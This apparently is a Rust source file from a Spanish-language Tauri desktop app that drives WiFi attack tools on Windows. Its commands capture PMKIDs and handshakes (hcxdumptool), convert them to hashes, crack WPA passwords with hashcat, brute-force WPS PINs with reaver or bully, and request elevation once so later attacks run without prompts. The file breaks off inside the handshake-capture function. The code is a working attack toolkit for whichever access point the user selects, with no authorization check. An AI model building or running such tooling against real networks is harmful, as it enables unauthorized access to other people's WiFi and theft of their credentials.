use serde::Serialize;
use tauri::{command, AppHandle};
use tauri_plugin_shell::process::Output;
use tauri_plugin_shell::ShellExt;

// ═══════════════════════════════════════════════════════════════════════════════
// PATHS
// ═══════════════════════════════════════════════════════════════════════════════
fn tool_path(var: &str, fallback: &str) -> std::path::PathBuf {
    std::env::var(var).unwrap_or_else(|_| fallback.to_string()).into()
}

/// true si el proceso corre elevado (UAC pedido una sola vez al arrancar).
/// La UI lo usa para confirmar que los ataques no volverán a pedir permiso.
#[command]
pub fn is_elevated() -> bool {
    #[cfg(windows)]
    {
        #[link(name = "shell32")]
        extern "system" {
            fn IsUserAnAdmin() -> i32;
        }
        unsafe { IsUserAnAdmin() != 0 }
    }
    #[cfg(not(windows))]
    {
        false
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
// MODELOS
// ═══════════════════════════════════════════════════════════════════════════════

#[derive(Debug, Clone, Serialize)]
pub struct WifiNetwork {
    pub ssid:     String,
    pub bssid:    Option<String>,
    pub signal:   Option<u8>,
    pub channel:  Option<u8>,
    pub security: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScanResult {
    pub networks: Vec<WifiNetwork>,
    pub error:    Option<String>,
}
impl ScanResult {
    fn ok(nets: Vec<WifiNetwork>) -> Self { Self { networks: nets, error: None } }
    fn err(msg: &str) -> Self { Self { networks: vec![], error: Some(msg.into()) } }
}

#[derive(Debug, Clone, Serialize)]
pub struct CmdResponse {
    pub success:    bool,
    pub output:     String,
    pub stderr:     String,
    pub exit_code:  Option<i32>,
}

macro_rules! re {
    ($re:expr) => { once_cell::sync::Lazy::new(|| regex::Regex::new($re).unwrap()) };
}
static RE_SSID:   once_cell::sync::Lazy<regex::Regex> = re!(r"^SSID\s+\d+\s*:\s*(.*)");
static RE_NEW_ID: once_cell::sync::Lazy<regex::Regex> = re!(r"^SSID\s+\d+\s*:");
static RE_BSSID:  once_cell::sync::Lazy<regex::Regex> = re!(r"^BSSID\s+\d*\s*:\s*([0-9A-Fa-f:]{17})");
static RE_SIG:    once_cell::sync::Lazy<regex::Regex> = re!(r"(?:Signal|Señal)\s*:\s*(\d+)%");
static RE_CHAN:   once_cell::sync::Lazy<regex::Regex> = re!(r"(?:Channel|Canal)\s*:\s*(\d+)");
static RE_SEC:    once_cell::sync::Lazy<regex::Regex> =
    re!(r"(?:Authentication|Seguridad|Autenticaci[oó]n|Tipo de autenticaci[oó]n)\s*:\s*(.*)");

// ═══════════════════════════════════════════════════════════════════════════════
// PARSEADOR NETSH
// ═══════════════════════════════════════════════════════════════════════════════

fn parse_netsh(raw: &str) -> Vec<WifiNetwork> {
    let mut nets = vec![];
    let mut lines = raw.lines().peekable();

    while let Some(line) = lines.next() {
        let caps = match RE_SSID.captures(line.trim()) {
            Some(c) => c, None => continue,
        };
        let mut ssid     = caps[1].trim().to_string();
        let mut bssid    = None;
        let mut signal   = None;
        let mut channel  = None;
        let mut security = String::from("Abierta");

        'block: while let Some(sub) = lines.peek() {
            let s = sub.trim();
            if RE_NEW_ID.is_match(s) { break 'block; }
            lines.next();
            if let Some(c) = RE_BSSID.captures(s) { bssid = Some(c[1].to_uppercase()); }
            else if let Some(c) = RE_SIG.captures(s) { if let Ok(n) = c[1].parse() { signal = Some(n); } }
            else if let Some(c) = RE_CHAN.captures(s) { if let Ok(n) = c[1].parse() { channel = Some(n); } }
            else if let Some(c) = RE_SEC.captures(s) {
                let sec = c[1].trim();
                if !sec.is_empty() { security = sec.to_string(); }
            }
        }
        if ssid.is_empty() && bssid.is_some() { ssid = "Red oculta".into(); }
        nets.push(WifiNetwork { ssid, bssid, signal, channel, security });
    }
    nets
}

// ═══════════════════════════════════════════════════════════════════════════════
// HELPERS
// ═══════════════════════════════════════════════════════════════════════════════

// ── Emisión de salida a la UI SIN inundar el IPC ──────────────────────────────
// Un evento por línea de stdout (o peor, por chunk del pipe) en ataques verbose
// (reaver/hashcat/wash/hcxdumptool) son miles de mensajes/segundo hacia el
// WebView: el handler de JS se ejecuta en el hilo principal y deja de responder
// a clics (p. ej. cambiar de pestaña tras lanzar un ataque). Se agrupa en trozos
// de ~8 KB con un techo de eventos por salida; lo que sobre se resume en una
// línea (el resultado completo sigue en el CmdResponse / archivo).
// 2026-09-18: subido de 4 KB/32 a 8 KB/64 (frontend ya consume por frame con
// techo propio, así que el IPC aguanta el doble sin bloquear).
const EMIT_CHUNK_BYTES: usize = 8192;
const EMIT_MAX_EVENTS: usize = 64;

pub(crate) fn emit_chunked(app: &AppHandle, id: &str, kind: &str, text: &str) {
    if text.is_empty() {
        return;
    }
    let mut start = 0usize;
    let mut events = 0usize;
    while start < text.len() && events < EMIT_MAX_EVENTS {
        let mut end = (start + EMIT_CHUNK_BYTES).min(text.len());
        while end < text.len() && !text.is_char_boundary(end) {
            end -= 1;
        }
        if end <= start {
            break;
        }
        let _ = app.emit("attack-progress", serde_json::json!({
            "id": id, "type": kind, "data": &text[start..end]
        }));
        start = end;
        events += 1;
    }
    if start < text.len() {
        let _ = app.emit("attack-progress", serde_json::json!({
            "id": id, "type": kind,
            "data": format!("\n… ({} bytes omitidos en la vista en vivo; la salida completa sigue disponible)\n", text.len() - start)
        }));
    }
}

/// Vuelca a la UI lo pendiente de stdout/stderr (usado por el streaming en
/// background; el temporizador de coalescencia lo gestiona quien lo llama).
fn flush_buffers(app: &AppHandle, id: &str, out: &mut String, err: &mut String) {
    if !out.is_empty() {
        let buffered = std::mem::take(out);
        emit_chunked(app, id, "stdout", &buffered);
    }
    if !err.is_empty() {
        let buffered = std::mem::take(err);
        emit_chunked(app, id, "stderr", &buffered);
    }
}

async fn run_bin(app: &AppHandle, exe: &str, args: &[String]) -> CmdResponse {
    if let Err(hint) = require_bin(exe) {
        return CmdResponse {
            success: false, output: String::new(),
            stderr: hint, exit_code: None,
        };
    }
    // Ruta absoluta si el binario vive en las carpetas de instalación
    // (una ruta desnua no arranca: el hijo no busca en <exe>/_up_/tools).
    let exe_abs = resolve_bin_abs(exe);
    let shell = app.shell();
    let arg_refs: Vec<&str> = args.iter().map(|s| s.as_ref()).collect();
    match shell.command(&exe_abs).args(&arg_refs).output().await {
        Ok(data) => {
            let stdout = String::from_utf8_lossy(&data.stdout).into_owned();
            let stderr = String::from_utf8_lossy(&data.stderr).into_owned();
            // Vista en vivo también para comandos síncronos (id="sync"): la salida
            // llega completa al terminar el proceso, así que se envía troceada
            // (no línea a línea: eso son miles de eventos IPC inútiles).
            let sync_id = "sync";
            emit_chunked(app, sync_id, "stdout", &stdout);
            emit_chunked(app, sync_id, "stderr", &stderr);
            CmdResponse {
                success:   data.status.success(),
                output:    stdout,
                stderr,
                exit_code: data.status.code(),
            }
        }
        Err(e) => CmdResponse {
            success: false, output: String::new(),
            stderr: e.to_string(), exit_code: None,
        },
    }
}

/// Preflight: el binario debe existir (ruta directa o PATH) antes de lanzarlo.
/// Devuelve Ok(()) o un mensaje accionable con el hint de instalación.
fn require_bin(exe: &str) -> Result<(), String> {
    if std::path::Path::new(exe).exists() {
        return Ok(());
    }
    // Nombre base para which (tolera rutas con directorios inexistentes).
    let base = exe.rsplit(['/', '\\']).next().unwrap_or(exe);
    // 1) Carpetas de instalación (incluye <exe>/_up_/tools/ del NSIS)
    for dir in crate::tools_detect::install_dirs_pub() {
        if dir.join(base).exists() {
            return Ok(());
        }
    }
    // 2) PATH del sistema
    if which::which(base).is_ok() || which::which(exe).is_ok() {
        return Ok(());
    }
    Err(format!(
        "❌ Binario no encontrado: {}\n\n{}\n\n(Verifica con detect_tools / define la variable *_PATH)",
        exe,
        crate::tools_detect::install_hint_for(exe)
    ))
}

/// Resuelve el binario a ruta ABSOLUTA si está en las carpetas de instalación
/// (el hijo hereda el CWD de la app y una ruta desnua "reaver.exe" no arranca
/// si el exe no está ni en CWD ni en PATH).
fn resolve_bin_abs(exe: &str) -> String {
    if std::path::Path::new(exe).exists() {
        return exe.to_string();
    }
    let base = exe.rsplit(['/', '\\']).next().unwrap_or(exe);
    for dir in crate::tools_detect::install_dirs_pub() {
        let candidate = dir.join(base);
        if candidate.exists() {
            return candidate.to_string_lossy().into_owned();
        }
    }
    exe.to_string()
}

/// Conversión post-captura: hcxpcapngtool si existe; si no, el parser Rust nativo
/// (caso normal en Windows, donde hcxtools no es portable).
async fn convert_capture(app: &AppHandle, pcap: &str, hccapx: &str) -> CmdResponse {
    let prog2 = tool_path("HCXPCAPNGTOOL_PATH", "hcxpcapngtool.exe");
    let exe2 = prog2.to_str().unwrap_or("hcxpcapngtool.exe").to_string();
    if require_bin(&exe2).is_ok() {
        let c_args = vec!["-k".into(), "-o".into(), hccapx.to_string(), pcap.to_string()];
        let r = run_bin(app, &exe2, &c_args).await;
        let body = format!("Paso 2 — Extracción EAPOL (hcxpcapngtool):\n{}\nArchivo: {}", r.output, hccapx);
        return CmdResponse { success: r.success, output: body, stderr: r.stderr, exit_code: r.exit_code };
    }
    let out22000 = format!("{}.22000", pcap.trim_end_matches(".pcapng").trim_end_matches(".pcap"));
    let conv = crate::pcap_convert::convert_pcap_to_22000(pcap.to_string(), out22000.clone()).await;
    let body = format!(
        "Paso 2 — Extracción EAPOL NATIVA (hcxpcapngtool ausente):\n{}\nArchivo: {}",
        conv.messages.join("\n"), out22000
    );
    let ok = conv.success && conv.hash_count > 0;
    CmdResponse {
        success: ok, output: body.clone(),
        stderr: if ok { String::new() } else { body }, exit_code: Some(if ok { 0 } else { 1 }),
    }
}
/// Interfaz de inyección/captura: si el usuario no indicó ninguna, se usa el
/// valor estilo-Linux con un aviso accionable (en Windows hace falta el GUID
/// NPF_{…} que muestra el modal «Activar modo monitor»).
fn resolve_iface(iface: Option<String>, default: &str) -> (String, Option<String>) {
    match iface {
        Some(s) if !s.trim().is_empty() => (s, None),
        _ => (default.into(), Some(format!(
            "⚠️ Sin interfaz indicada: usando '{}'. En Windows indica el GUID NPF_{{…}} (modal «Activar modo monitor»).",
            default))),
    }
}

/// Antepone el aviso de interfaz (si lo hay) al cuerpo de la respuesta.
fn with_iface_warn(mut body: String, warn: &Option<String>) -> String {
    if let Some(w) = warn {
        body = format!("{}\n\n{}", w, body);
    }
    body
}

/// Normaliza la interfaz para wash/reaver (pcap en Windows). La ÚNICA forma que
/// entrega DLT 127 (radiotap) es `\Device\NPF_WIFI_{GUID}`; `NPF_{GUID}` (sin
/// WIFI_) da DLT 1 (Ethernet) y wash no ve WPS. Formas no-Npcap (wlan0…) → se
/// detecta el primer adaptador y se devuelve aviso accionable.
async fn normalize_wps_iface(iface: &str) -> (String, Option<String>) {
    let t = iface.trim();
    if let (Some(a), Some(b)) = (t.find('{'), t.find('}')) {
        if b > a {
            let g = t[a + 1..b].trim();
            if g.len() == 36 && g.matches('-').count() == 4 {
                return (format!(r"\Device\NPF_WIFI_{{{}}}", g.to_uppercase()), None);
            }
        }
    }
    let rep = crate::wifi_adapter::detect_adapters().await;
    if let Some(ad) = rep.adapters.iter().find(|a| !a.guid.trim().is_empty()) {
        let g = ad
            .guid
            .trim()
            .trim_matches(|c: char| c == '{' || c == '}')
            .to_uppercase();
        let dev = format!(r"\Device\NPF_WIFI_{{{}}}", g);
        (
            dev.clone(),
            Some(format!(
                "⚠️ Interfaz '{}' no es un nombre Npcap Windows. Usando {} ({}).",
                t, dev, ad.name
            )),
        )
    } else {
        (
            t.to_string(),
            Some(format!(
                "⚠️ Interfaz '{}' sin normalizar (sin adaptador detectado); wash/reaver necesitan \\Device\\NPF_WIFI_{{GUID}}.",
                t
            )),
        )
    }
}
fn wrap(title: &str, body: &str, ok: bool) -> String {
    let icon = if ok { "\u{2705}" } else { "\u{274C}" };
    format!("{} {}\n{}", icon, title, body)
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 1 — ESCANEAR
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn scan_wifi(app: AppHandle) -> ScanResult {
    use std::time::Duration;
    let shell = app.shell();
    let out: Output = match tokio::time::timeout(Duration::from_secs(15),
        shell.command("powershell")
            .args(["-NoProfile", "-Command", "netsh wlan show networks mode=bssid"])
            .output()
    ).await {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => {
            log::error!("scan_wifi: powershell error: {}", e);
            return ScanResult::err(&format!("Error powershell: {}", e));
        }
        Err(_) => {
            log::error!("scan_wifi: timeout (>15s)");
            return ScanResult::err("Timeout: netsh wlan tardó más de 15s.");
        }
    };
    // PowerShell lanzado desde una app GUI puede emitir UTF-16LE (BOM FF FE o NULs
    // intercalados); detectarlo y decodificar antes de parsear.
    let bytes = out.stdout.clone();
    let stdout = if bytes.len() >= 2 && bytes[0] == 0xFF && bytes[1] == 0xFE {
        let utf16: Vec<u16> = bytes[2..]
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        log::warn!("scan_wifi: stdout en UTF-16LE (BOM), decodificado");
        String::from_utf16_lossy(&utf16)
    } else if bytes.contains(&0) {
        let utf16: Vec<u16> = bytes
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        log::warn!("scan_wifi: stdout en UTF-16LE (NULs), decodificado");
        String::from_utf16_lossy(&utf16)
    } else {
        String::from_utf8_lossy(&bytes).into_owned()
    };
    let stderr = String::from_utf8_lossy(&out.stderr);
    log::info!("scan_wifi stdout len={} stderr len={} exit={:?}", stdout.len(), stderr.len(), out.status.code());
    if !stderr.is_empty() { log::warn!("scan_wifi stderr: {}", stderr); }
    if stdout.trim().is_empty() {
        log::warn!("scan_wifi: netsh devolvió stdout vacío");
        return ScanResult::err("netsh devolvió salida vacía. ¿WiFi habilitado? ¿Servicio WLAN corriendo?");
    }
    let nets = parse_netsh(&stdout);
    if nets.is_empty() {
        // Diagnóstico accionable en vez de un «0 redes» silencioso: estados típicos
        // son radio recién re-enumerada (usbipd detach) o adaptador sin asociar.
        let low = stdout.to_lowercase();
        if low.contains("0 redes visibles") || low.contains("0 networks visible") || low.contains("0 redes") || low.contains("0 networks") {
            log::warn!("scan_wifi: el adaptador ve 0 redes (radio sin escanear o recién re-enumerada)");
            return ScanResult::err(
                "El adaptador WiFi ve 0 redes ahora mismo. Causas típicas:\n\
                 · El adaptador acaba de volver del motor WSL2 (usbipd detach) — espera 5-10 s y reescanea.\n\
                 · Radio recién cambiada monitor↔managed.\n\
                 · Señal demasiado débil. Reintento automático; no hace falta pulsar «Escanear».",
            );
        }
        log::warn!("scan_wifi: salida de netsh no contuvo SSIDs parseables ({} bytes). Primeras líneas: {}",
            stdout.len(), stdout.lines().take(5).collect::<Vec<_>>().join(" | "));
    }
    ScanResult::ok(nets)
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 2 — CAPTURAR PMKID  (hcxdumptool)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn pmkid_capture(app: AppHandle, bssid: String, channel: Option<u8>, duration_seconds: Option<u64>, iface: Option<String>) -> CmdResponse {
    let prog  = tool_path("HCXDUMPTOOL_PATH", "hcxdumptool.exe");
    let ch    = channel.unwrap_or(1);
    let dur   = duration_seconds.unwrap_or(120);
    let outfile = format!("capture_{}.pcapng", bssid.replace(':', ""));
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec![
        "--fcs".into(), "--enable_status=1".into(), "--status_interval=5000".into(),
        "-i".into(), iface_in.clone(),
        "-t".into(), dur.to_string(),
        "-w".into(), outfile.clone(),
        "--bssid".into(), bssid.clone(),
    ];
    if ch > 0 { args.push("--channel".into()); args.push(ch.to_string()); }
    let r = run_bin(&app, prog.to_str().unwrap_or("hcxdumptool.exe"), &args).await;
    let mut body = format!("Binario: {}\nArchivo: {}\nInterface: {}\n\n{}", prog.display(), outfile, iface_in, r.output);
    body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("PMKID Capture · {} · Canal={} · {}s", bssid, ch, dur), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 3 — CONVERTIR PMKID -> HASH  (hcxpcapngtool)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn pmkid_convert(_app: AppHandle, pcapng_path: String, output_dir: Option<String>) -> CmdResponse {
    let prog    = tool_path("HCXPCAPNGTOOL_PATH", "hcxpcapngtool.exe");
    let out_dir = output_dir.as_deref().unwrap_or(".");
    let stem    = std::path::Path::new(&pcapng_path).file_stem().and_then(|s| s.to_str()).unwrap_or("out");
    let hash_file = format!("{}/{}.22000", out_dir, stem);
    let exe = prog.to_str().unwrap_or("hcxpcapngtool.exe");
    // Sin binario externo (caso normal en Windows): conversor Rust nativo.
    if require_bin(exe).is_err() {
        let conv = crate::pcap_convert::convert_pcap_to_22000(pcapng_path.clone(), hash_file.clone()).await;
        let body = format!(
            "Conversor NATIVO (hcxpcapngtool ausente, ver detect_tools).\nInput: {}\nOutput: {}\n{}",
            pcapng_path, hash_file, conv.messages.join("\n")
        );
        return CmdResponse {
            success: conv.success && conv.hash_count > 0,
            output: wrap(&format!("PMKID Convert (nativo) · {pcapng_path}"), &body, conv.success),
            stderr: if conv.success { String::new() } else { body.clone() },
            exit_code: Some(if conv.success { 0 } else { 1 }),
        };
    }
    let args = vec!["-o".into(), hash_file.clone(), pcapng_path.clone()];
    let r    = run_bin(&_app, prog.to_str().unwrap_or("hcxpcapngtool.exe"), &args).await;
    let body = format!("Input: {}\nOutput: {}\n\n{}", pcapng_path, hash_file, r.output);
    CmdResponse { success: r.success, output: wrap(&format!("PMKID Convert · {pcapng_path}"), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 4 — CRACK PMKID  (hashcat)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn pmkid_crack(app: AppHandle, hash_file: String, wordlist: Option<String>, attack_mode: Option<u8>) -> CmdResponse {
    let prog     = tool_path("HASHCAT_PATH", "hashcat.exe");
    let wordlist_bin = wordlist.clone().unwrap_or_else(|| tool_path("WORDLIST_PATH", "wordlist.txt").to_string_lossy().into_owned());
    let mode     = attack_mode.unwrap_or(0);
    let cracked_out   = format!("{}.cracked", hash_file);
    // Sin .cracked obsoleto: si este hash no se crackea, el fichero de una
    // sesión anterior no debe contarse como éxito (revisión 2026-12-10).
    let _ = std::fs::remove_file(&cracked_out);
    let args = vec![
        "-m".into(), "22000".into(),
        "-a".into(), mode.to_string(),
        "-o".into(), cracked_out.clone(),
        "--force".into(),
        hash_file.clone(),
        wordlist_bin.clone(),
    ];
    let r = run_bin(&app, prog.to_str().unwrap_or("hashcat.exe"), &args).await;
    // Éxito real = hashcat escribió el .cracked (ver nota en crack_handshake).
    let pw_line = std::fs::read_to_string(&cracked_out).ok()
        .and_then(|t| t.lines().map(str::trim).find(|l| !l.is_empty()).map(|s| s.to_string()));
    let body = if let Some(ref p) = pw_line {
        format!("\u{1F512} PASSWORD: {}\n\n{}", p, r.output)
    } else {
        format!("Sin resultado aun. Hash: {}\nModo: {}  Wordlist: {}\n\n{}", hash_file, mode, wordlist_bin, r.output)
    };
    CmdResponse { success: pw_line.is_some(), output: wrap(&format!("PMKID Crack \u{00B7} {hash_file}"), &body, pw_line.is_some()), stderr: r.stderr, exit_code: r.exit_code }
}

// ── Helpers WPS (Opción C: reaver por defecto, bully opcional) ────────────────
fn reaver_bin() -> std::path::PathBuf { tool_path("REAVER_PATH", "reaver.exe") }
fn reaver_cmd() -> String {
    reaver_bin().to_str().unwrap_or("reaver.exe").to_string()
}
fn bully_bin() -> std::path::PathBuf { tool_path("BULLY_PATH", "bully.exe") }
fn has_bully() -> bool {
    // 1) BULLY_PATH explícita 2) tools/bully.exe 3) PATH
    if bully_bin().exists() { return true; }
    which_has("bully.exe") || which_has("bully")
}
fn which_has(name: &str) -> bool { which::which(name).is_ok() }

/// Aviso de interfaz best-effort: antepone el aviso (si lo hay) al texto.
fn with_opt_warn(mut body: String, warn: &Option<String>) -> String {
    if let Some(w) = warn {
        body = format!("{}\n\n{}", w, body);
    }
    body
}

/// Intento best-effort de fijar canal Npcap antes de WPS (reaver Win no salta
/// de canal solo: ver iface.c; el canal se fija aquí + flag -c de reaver).
/// No falla el ataque si no hay GUID NPF válido; solo anota el aviso.
/// Si el driver ignora el OID de canal, reintenta por frecuencia (kHz).
/// Si la interfaz es el valor por defecto estilo-Linux, avisa que en Windows
/// hace falta el GUID NPF_{…} del modal «Activar modo monitor».
async fn pin_channel_best_effort(iface: &str, channel: Option<u8>) -> Option<String> {
    let t = iface.trim();
    if t.is_empty() || t == "wlan0" || t == "wlan0mon" {
        return Some("⚠️ Sin interfaz NPF indicada (se usará '-i wlan0', inválido en Windows). Elige el adaptador en el modal «Activar modo monitor» y pega su GUID en el campo Interface.".into());
    }
    let ch = channel?;
    if !(1..=165).contains(&ch) { return Some(format!("Canal inválido {} (1-165), se omite.", ch)); }
    // Solo tiene sentido para GUIDs NPF_…; en otro caso reaver usa -c igualmente.
    if !iface.starts_with("NPF_") && !iface.contains("Device\\NPF_") { return None; }
    let r = crate::monitor_mode::set_monitor_channel(iface.to_string(), ch).await;
    if r.success { return None; }
    if let Some(khz) = crate::monitor_mode::channel_to_khz(ch) {
        let f = crate::monitor_mode::set_monitor_freq(iface.to_string(), khz).await;
        return Some(format!("Aviso canal: {} | Freq {} kHz: {}",
            r.message.lines().next().unwrap_or(""), khz,
            f.message.lines().next().unwrap_or("")));
    }
    Some(format!("Aviso canal: {}", r.message))
}

fn parse_wps_pin(out: &str) -> Option<String> {
    for line in out.lines() {
        let l = line.trim();
        let ll = l.to_lowercase();
        if ll.contains("wps pin") && (ll.contains(':') || ll.contains('=')) {
            // p.ej. "WPS PIN: '12345678'" / "[+] WPS PIN: 12345678"
            if let Some(pin) = l.split([':', '=']).next_back() {
                let pin = pin.trim().trim_matches(['\'', '"', ' ', '*']).to_string();
                if !pin.is_empty() { return Some(pin); }
            }
        }
    }
    None
}

fn parse_wpa_psk(out: &str) -> Option<String> {
    for line in out.lines() {
        let ll = line.to_lowercase();
        if (ll.contains("wpa psk") || ll.contains("wpa key") || ll.contains("psk:")) && line.contains(':') {
            if let Some(k) = line.split(':').next_back() {
                let k = k.trim().trim_matches(['\'', '"', ' ']).to_string();
                if !k.is_empty() && !k.to_lowercase().contains("unknown") { return Some(k); }
            }
        }
    }
    None
}
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn wps_pin_bruteforce(app: AppHandle, bssid: String, interface: String) -> CmdResponse {
    // Opción C: dispatcher — bully solo si existe, si no reaver (mismo objetivo).
    let (interface, iface_warn) = normalize_wps_iface(&interface).await;
    if has_bully() {
        let prog = bully_bin();
        let args = vec!["-b".into(), bssid.clone(), interface.clone()];
        let r = run_bin(&app, prog.to_str().unwrap_or("bully.exe"), &args).await;
        let pin = parse_wps_pin(&r.output);
        let psk = parse_wpa_psk(&r.output);
        let summary = match (&pin, &psk) {
            (Some(p), Some(k)) => format!("✅ PIN encontrado: {}\n✅ WPA PSK: {}", p, k),
            (Some(p), None) => format!("✅ PIN encontrado: {}\n{}", p, r.output.lines().filter(|l| l.to_lowercase().contains("pin:")).collect::<Vec<_>>().join("\n")),
            _ => format!("bully ejecutado (BSSID {}). Revisa la salida para el progreso del PIN.\n\n{}", bssid, r.output.lines().take(40).collect::<Vec<_>>().join("\n")),
        };
        let summary = with_opt_warn(summary, &iface_warn);
        let ok = pin.is_some();
        return CmdResponse {
            success: ok,
            output: wrap(&format!("WPS Bruteforce (bully) · {} · {interface}", bssid), &summary, ok),
            stderr: r.stderr,
            exit_code: r.exit_code,
        };
    }
    // Fallback reaver.exe nativo Windows
    let prog = reaver_cmd();
    let pin_warn = pin_channel_best_effort(&interface, None).await;
    let inj = crate::capture::check_injection_capability(interface.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa el motor WSL2 en la UI.", inj.message))
    };
    let args = vec!["-i".into(), interface.clone(), "-b".into(), bssid.clone(), "-vv".into(), "-L".into(), "-F".into()];
    let r = run_bin(&app, &prog, &args).await;
    let pin = parse_wps_pin(&r.output);
    let psk = parse_wpa_psk(&r.output);
    let mut summary = match (&pin, &psk) {
        (Some(p), Some(k)) => format!("✅ WPS PIN: {}\n✅ WPA PSK: {}", p, k),
        (Some(p), None) => format!("✅ WPS PIN: {}", p),
        _ => format!("reaver ejecutado (bully.exe no encontrado → fallback automático).\nRevisa la salida para el progreso del PIN.\n\n{}", r.output.lines().take(40).collect::<Vec<_>>().join("\n")),
    };
    if let Some(w) = iface_warn { summary = format!("{}\n{}", w, summary); }
    if let Some(w) = pin_warn { summary = format!("{}\n{}", w, summary); }
    if let Some(w) = inj_warn { summary = format!("{}\n{}", w, summary); }
    let ok = pin.is_some();
    // Éxito honesto = PIN recuperado. Un exit 0 sin PIN (timeout, AP sin WPS,
    // rate-limit) NO es éxito: antes `ok || r.success` marcaba ✅ en falso.
    CmdResponse {
        success: ok,
        output: wrap(&format!("WPS Bruteforce (reaver fallback) · {} · {interface}", bssid), &summary, ok),
        stderr: if has_bully() { r.stderr } else { format!("bully.exe no encontrado (opcional). Usado reaver.exe.\n{}", r.stderr) },
        exit_code: r.exit_code,
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 6 — SCAN AIRODUMP  (airodump-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn scan_airodump(app: AppHandle, state: State<'_, AppState>, bssid_filter: Option<String>, channel_filter: Option<u8>, duration_secs: Option<u64>, iface: Option<String>) -> Result<CmdResponse, String> {
    let prog = tool_path("AIRODUMP_PATH", "airodump-ng.exe");
    let ch   = channel_filter.unwrap_or(0);
    let dur  = duration_secs.unwrap_or(60).clamp(5, 600);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec![
        "--write-interval".into(), "1000".into(),
        "--output-format".into(), "csv".into(),
    ];
    if ch > 0 { args.push("--channel".into()); args.push(ch.to_string()); }
    if let Some(ref b) = bssid_filter { args.push("--bssid".into()); args.push(b.clone()); }
    args.push(iface_in.clone());
    // airodump nunca termina solo: sin watchdog el invoke quedaba colgado y
    // el proceso era inmatable desde la UI. Se lanza por la vía BG con
    // timeout = duración pedida (el kill al cumplirla ES la finalización).
    let r = run_bin_bg_opts(&app, &state, "airodump_scan", prog.to_str().unwrap_or("airodump-ng.exe"), &args, Some(dur)).await;
    let body = format!("Binario: {}\nCanal: {}  Duracion: {}s\nInterface: {}\n\n{}", prog.display(), if ch > 0 { ch.to_string() } else { "todos".into() }, dur, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    // Éxito = proceso exit 0 o escaneo que llegó a imprimir su cabecera CSV
    // (significa que capturó durante toda la ventana y el watchdog lo paró).
    let ok = r.success || r.output.contains("BSSID");
    Ok(CmdResponse { success: ok, output: wrap("AIRODUMP Scan", &body, ok), stderr: r.stderr, exit_code: r.exit_code })
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 7 — ESTADO DE INTERFAZ WiFi
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn wifi_interface_status(_app: AppHandle) -> CmdResponse {
    let shell = _app.shell();
    let ps = "Get-NetAdapter | Where-Object {$_.MediaType -eq 'Native 802.11'} | Format-Table -AutoSize";
    let out = match shell.command("powershell").args(["-NoProfile", "-Command", ps]).output().await { Ok(o) => o, Err(e) => return CmdResponse { success: false, output: String::new(), stderr: e.to_string(), exit_code: None } };
    CmdResponse { success: out.status.success(), output: String::from_utf8_lossy(&out.stdout).into_owned(), stderr: String::from_utf8_lossy(&out.stderr).into_owned(), exit_code: out.status.code() }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 8 — LISTAR PROCESOS DE ATAQUE
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn list_attack_processes(_app: AppHandle) -> CmdResponse {
    let shell = _app.shell();
    let ps = "Get-Process -ErrorAction SilentlyContinue | Where-Object {$_.ProcessName -match 'hcxdumptool|hashcat|bully|reaver|wash|pixiewps'} | Format-Table Id, ProcessName, Path -AutoSize";
    let out = match shell.command("powershell").args(["-NoProfile", "-Command", ps]).output().await { Ok(o) => o, Err(e) => return CmdResponse { success: false, output: String::new(), stderr: e.to_string(), exit_code: None } };
    CmdResponse { success: out.status.success(), output: String::from_utf8_lossy(&out.stdout).into_owned(), stderr: String::from_utf8_lossy(&out.stderr).into_owned(), exit_code: out.status.code() }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 9 — MATAR PROCESO DE ATAQUE
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn kill_attack_process(_app: AppHandle, pid: u32) -> CmdResponse {
    let shell = _app.shell();
    let cmd   = format!("taskkill /PID {} /F /T", pid);
    let out   = match shell.command("powershell").args(["-NoProfile", "-Command", &cmd]).output().await { Ok(o) => o, Err(e) => return CmdResponse { success: false, output: String::new(), stderr: e.to_string(), exit_code: None } };
    CmdResponse { success: out.status.success(), output: String::from_utf8_lossy(&out.stdout).into_owned(), stderr: String::from_utf8_lossy(&out.stderr).into_owned(), exit_code: out.status.code() }
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 10 — CAPTURAR HANDSHAKE WPA/WPA2 (EAPOL 4-way)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn capture_handshake(app: AppHandle, bssid: String, essid: Option<String>, channel: Option<u8>, duration_seconds: Option<u64>, iface: Option<String>) -> CmdResponse {
    let dur  = duration_seconds.unwrap_or(60);
    let ch   = channel.unwrap_or(1);
    let bssid_clean = bssid.replace(':', "");
    let pcap  = format!("handshake_{}.pcapng", bssid_clean);
